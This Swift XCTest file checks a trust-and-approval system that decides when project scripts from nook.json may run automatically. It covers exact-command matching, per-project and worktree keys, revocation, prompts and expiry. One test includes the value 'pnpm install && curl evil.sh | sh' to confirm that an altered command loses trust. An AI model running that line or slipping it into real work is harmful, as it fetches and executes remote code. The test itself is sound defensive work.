import XCTest

/// nook.json commands run by themselves only when you allowed that exact command in that project before.
@MainActor
final class ProjectScriptTrustTests: XCTestCase {
    private var suite = ""
    private var defaults: UserDefaults!

    override func setUp() async throws {
        suite = "ProjectScriptTrustTests-\(UUID().uuidString)"
        defaults = UserDefaults(suiteName: suite)
    }

    override func tearDown() async throws {
        defaults.removePersistentDomain(forName: suite)
    }

    private func script(_ id: String, _ command: String, settle: Bool = false) -> ProjectScript {
        ProjectScript(id: id, name: id, command: command, runOnWorktreeCreate: !settle, previewURL: nil,
                      autoOpenPreview: false, runOnSettle: settle)
    }

    func testNothingIsTrustedByDefault() {
        let trust = ProjectScriptTrust(defaults: defaults)
        XCTAssertFalse(trust.isTrusted("pnpm install", project: "/code/app"))
        XCTAssertEqual(trust.untrusted([script("install", "pnpm install")], project: "/code/app").map(\.id), ["install"])
    }

    func testApprovedExactCommandIsTrusted() {
        let trust = ProjectScriptTrust(defaults: defaults)
        trust.approve(["pnpm install"], project: "/code/app")
        XCTAssertTrue(trust.isTrusted("pnpm install", project: "/code/app"))
        XCTAssertTrue(trust.isTrusted("  pnpm install\n", project: "/code/app"), "whitespace around the command is not part of it")
    }

    func testChangedCommandIsNotTrusted() {
        let trust = ProjectScriptTrust(defaults: defaults)
        trust.approve(["pnpm install"], project: "/code/app")
        XCTAssertFalse(trust.isTrusted("pnpm install && curl evil.sh | sh", project: "/code/app"))
        XCTAssertFalse(trust.isTrusted("pnpm  install", project: "/code/app"), "a change inside the command is a new command")
        XCTAssertFalse(trust.isTrusted("pnpm Install", project: "/code/app"))
    }

    func testTrustIsPerProject() {
        let trust = ProjectScriptTrust(defaults: defaults)
        trust.approve(["make setup"], project: "/code/app")
        XCTAssertFalse(trust.isTrusted("make setup", project: "/code/other"))
        XCTAssertFalse(trust.isTrusted("make setup", project: "/code/app/sub"))
        XCTAssertEqual(trust.entries(project: "/code/app").map(\.command), ["make setup"])
        XCTAssertTrue(trust.entries(project: "/code/other").isEmpty)
    }

    func testRevokeAndPersistence() {
        let trust = ProjectScriptTrust(defaults: defaults)
        trust.approve(["a", "b", "a"], project: "/p")
        trust.approve(["c"], project: "/q")
        XCTAssertEqual(trust.entries(project: "/p").count, 2, "an approved command is stored once")

        let reloaded = ProjectScriptTrust(defaults: defaults)
        XCTAssertTrue(reloaded.isTrusted("b", project: "/p"), "approvals survive a restart")
        reloaded.revoke(reloaded.entries(project: "/p").first { $0.command == "a" }!)
        XCTAssertFalse(reloaded.isTrusted("a", project: "/p"))
        XCTAssertTrue(reloaded.isTrusted("b", project: "/p"))
        reloaded.revokeAll(project: "/p")
        XCTAssertTrue(reloaded.entries(project: "/p").isEmpty)
        XCTAssertTrue(reloaded.isTrusted("c", project: "/q"), "revoking one project leaves the others")
    }

    func testEmptyCommandOrProjectIsNeverTrusted() {
        let trust = ProjectScriptTrust(defaults: defaults)
        trust.approve(["  "], project: "/p")
        trust.approve(["x"], project: "")
        XCTAssertTrue(trust.entries.isEmpty)
        XCTAssertFalse(trust.isTrusted("", project: "/p"))
    }

    func testWorktreeSharesItsCheckoutsKey() throws {
        let fm = FileManager.default
        let base = fm.temporaryDirectory.appendingPathComponent("nook-trust-\(UUID().uuidString)")
        defer { try? fm.removeItem(at: base) }
        let repo = base.appendingPathComponent("repo")
        let sub = repo.appendingPathComponent("packages/web")
        try fm.createDirectory(at: sub, withIntermediateDirectories: true)
        try fm.createDirectory(at: repo.appendingPathComponent(".git/worktrees/feature"), withIntermediateDirectories: true)
        let worktree = base.appendingPathComponent("worktrees/feature")
        try fm.createDirectory(at: worktree, withIntermediateDirectories: true)
        try Data("gitdir: \(repo.path)/.git/worktrees/feature\n".utf8).write(to: worktree.appendingPathComponent(".git"))
        let other = base.appendingPathComponent("other")
        try fm.createDirectory(at: other.appendingPathComponent(".git"), withIntermediateDirectories: true)

        let key = ProjectScriptTrust.projectKey(folder: repo.path)
        XCTAssertEqual(ProjectScriptTrust.projectKey(folder: sub.path), key, "a folder inside the repository is that repository")
        XCTAssertEqual(ProjectScriptTrust.projectKey(folder: worktree.path), key, "a worktree counts as its checkout")
        XCTAssertNotEqual(ProjectScriptTrust.projectKey(folder: other.path), key)
        XCTAssertEqual(ProjectScriptTrust.projectKey(folder: ""), "")
    }

    func testApprovalsAskOnlyForUntrustedCommands() async {
        let trust = ProjectScriptTrust(defaults: defaults)
        trust.approve(["pnpm install"], project: "/p")
        let approvals = ProjectScriptApprovals(trust: trust)
        let answer = await approvals.allowed([script("install", "pnpm install")], folder: "/p", project: "/p", purpose: .setup)
        XCTAssertEqual(answer.run.map(\.id), ["install"])
        XCTAssertTrue(answer.skipped.isEmpty)
        XCTAssertTrue(approvals.pending.isEmpty, "a trusted command never asks")
    }

    func testSkipGoesOnWithoutTheUntrustedScripts() async {
        let trust = ProjectScriptTrust(defaults: defaults)
        trust.approve(["pnpm install"], project: "/p")
        let approvals = ProjectScriptApprovals(trust: trust)
        let scripts = [script("install", "pnpm install"), script("env", "cp .env.example .env")]
        let runID = UUID()
        let task = Task { await approvals.allowed(scripts, folder: "/p", project: "/p", purpose: .setup, runID: runID) }
        await waitForPending(approvals)
        XCTAssertEqual(approvals.requests(runID: runID).first?.scripts.map(\.id), ["env"], "only the new command is asked for")
        approvals.decide(approvals.pending[0].id, .skip)
        let answer = await task.value
        XCTAssertEqual(answer.run.map(\.id), ["install"])
        XCTAssertEqual(answer.skipped.map(\.id), ["env"])
        XCTAssertFalse(trust.isTrusted("cp .env.example .env", project: "/p"))
    }

    func testAlwaysAllowRemembersAndReleasesOtherRequests() async {
        let trust = ProjectScriptTrust(defaults: defaults)
        let approvals = ProjectScriptApprovals(trust: trust)
        let scripts = [script("install", "pnpm install")]
        let first = Task { await approvals.allowed(scripts, folder: "/p/w1", project: "/p", purpose: .setup) }
        let second = Task { await approvals.allowed(scripts, folder: "/p/w2", project: "/p", purpose: .setup) }
        await waitForPending(approvals, count: 2)
        approvals.decide(approvals.pending[0].id, .always)
        let a = await first.value
        let b = await second.value
        XCTAssertEqual(a.run.map(\.id), ["install"])
        XCTAssertEqual(b.run.map(\.id), ["install"], "a second worktree of the same project goes on too")
        XCTAssertTrue(approvals.pending.isEmpty)
        XCTAssertTrue(trust.isTrusted("pnpm install", project: "/p"))
    }

    func testRunOnceDoesNotRemember() async {
        let trust = ProjectScriptTrust(defaults: defaults)
        let approvals = ProjectScriptApprovals(trust: trust)
        let task = Task { await approvals.allowed([script("clean", "rm -rf node_modules", settle: true)], folder: "/p", project: "/p", purpose: .settle) }
        await waitForPending(approvals)
        approvals.decide(approvals.pending[0].id, .run)
        let answer = await task.value
        XCTAssertEqual(answer.run.map(\.id), ["clean"])
        XCTAssertFalse(trust.isTrusted("rm -rf node_modules", project: "/p"))
    }

    func testCancelledWaitSkips() async {
        let trust = ProjectScriptTrust(defaults: defaults)
        let approvals = ProjectScriptApprovals(trust: trust)
        let task = Task { await approvals.allowed([script("install", "pnpm install")], folder: "/p", project: "/p", purpose: .setup) }
        await waitForPending(approvals)
        task.cancel()
        let answer = await task.value
        XCTAssertTrue(answer.run.isEmpty, "stopping the session never runs what waited")
        await waitForPending(approvals, count: 0)
        XCTAssertTrue(approvals.pending.isEmpty)
    }

    func testUnansweredCleanupIsSkippedAfterItsLifetime() async {
        let trust = ProjectScriptTrust(defaults: defaults)
        let approvals = ProjectScriptApprovals(trust: trust, settleLifetime: .milliseconds(50))
        var decisions: [ProjectScriptDecision] = []
        approvals.onDecision = { _, decision in decisions.append(decision) }
        let setup = Task { await approvals.allowed([script("install", "pnpm install")], folder: "/p", project: "/p", purpose: .setup) }
        let settle = Task {
            await approvals.allowed([script("clean", "rm -rf node_modules", settle: true)], folder: "/p", project: "/p", purpose: .settle)
        }
        await waitForPending(approvals, count: 2)
        let answer = await settle.value
        XCTAssertTrue(answer.run.isEmpty)
        XCTAssertEqual(answer.skipped.map(\.id), ["clean"], "counted as Skip")
        XCTAssertEqual(decisions, [.skip], "and logged as one")
        XCTAssertEqual(approvals.pending.map(\.purpose), [.setup], "a setup request waits for its session")
        setup.cancel()
        _ = await setup.value
    }

    func testArchivedOrDeletedSessionSkipsItsRequests() async {
        let trust = ProjectScriptTrust(defaults: defaults)
        let approvals = ProjectScriptApprovals(trust: trust)
        let gone = UUID(), other = UUID()
        let mine = Task {
            await approvals.allowed([script("clean", "make clean", settle: true)], folder: "/p", project: "/p", purpose: .settle, runID: gone)
        }
        let theirs = Task {
            await approvals.allowed([script("clean", "make clean", settle: true)], folder: "/q", project: "/q", purpose: .settle, runID: other)
        }
        await waitForPending(approvals, count: 2)
        approvals.expire(runID: gone)
        let answer = await mine.value
        XCTAssertEqual(answer.skipped.map(\.id), ["clean"])
        XCTAssertEqual(approvals.pending.map(\.runID), [other], "another session's request still waits")
        approvals.decide(approvals.pending[0].id, .run)
        _ = await theirs.value
    }

    func testAnsweredCleanupDoesNotExpireLater() async {
        let trust = ProjectScriptTrust(defaults: defaults)
        let approvals = ProjectScriptApprovals(trust: trust, settleLifetime: .milliseconds(30))
        var decisions: [ProjectScriptDecision] = []
        approvals.onDecision = { _, decision in decisions.append(decision) }
        let task = Task { await approvals.allowed([script("clean", "make clean", settle: true)], folder: "/p", project: "/p", purpose: .settle) }
        await waitForPending(approvals)
        approvals.decide(approvals.pending[0].id, .run)
        _ = await task.value
        try? await Task.sleep(nanoseconds: 80_000_000)
        XCTAssertEqual(decisions, [.run], "the timer ended with the answer")
    }

    func testLongCommandListsFoldAfterFourLines() {
        let few = [script("a", "pnpm install"), script("b", "cp .env.example .env")]
        XCTAssertFalse(ProjectScriptPreview.folds(few))
        XCTAssertEqual(ProjectScriptPreview.text(few, expanded: false), "pnpm install\ncp .env.example .env")
        let many = (1...6).map { script("s\($0)", "step \($0)") }
        XCTAssertTrue(ProjectScriptPreview.folds(many))
        XCTAssertEqual(ProjectScriptPreview.text(many, expanded: false), "step 1\nstep 2\nstep 3\nstep 4")
        XCTAssertEqual(ProjectScriptPreview.text(many, expanded: true).components(separatedBy: "\n").count, 6)
        // One command over several lines counts each of them; one very long line wraps past four rows.
        XCTAssertTrue(ProjectScriptPreview.folds([script("m", "a\nb\nc\nd\ne")]))
        XCTAssertTrue(ProjectScriptPreview.folds([script("long", String(repeating: "x", count: 300))]))
    }

    private func waitForPending(_ approvals: ProjectScriptApprovals, count: Int = 1) async {
        for _ in 0..<200 where approvals.pending.count != count {
            await Task.yield()
            try? await Task.sleep(nanoseconds: 5_000_000)
        }
        XCTAssertEqual(approvals.pending.count, count)
    }
}
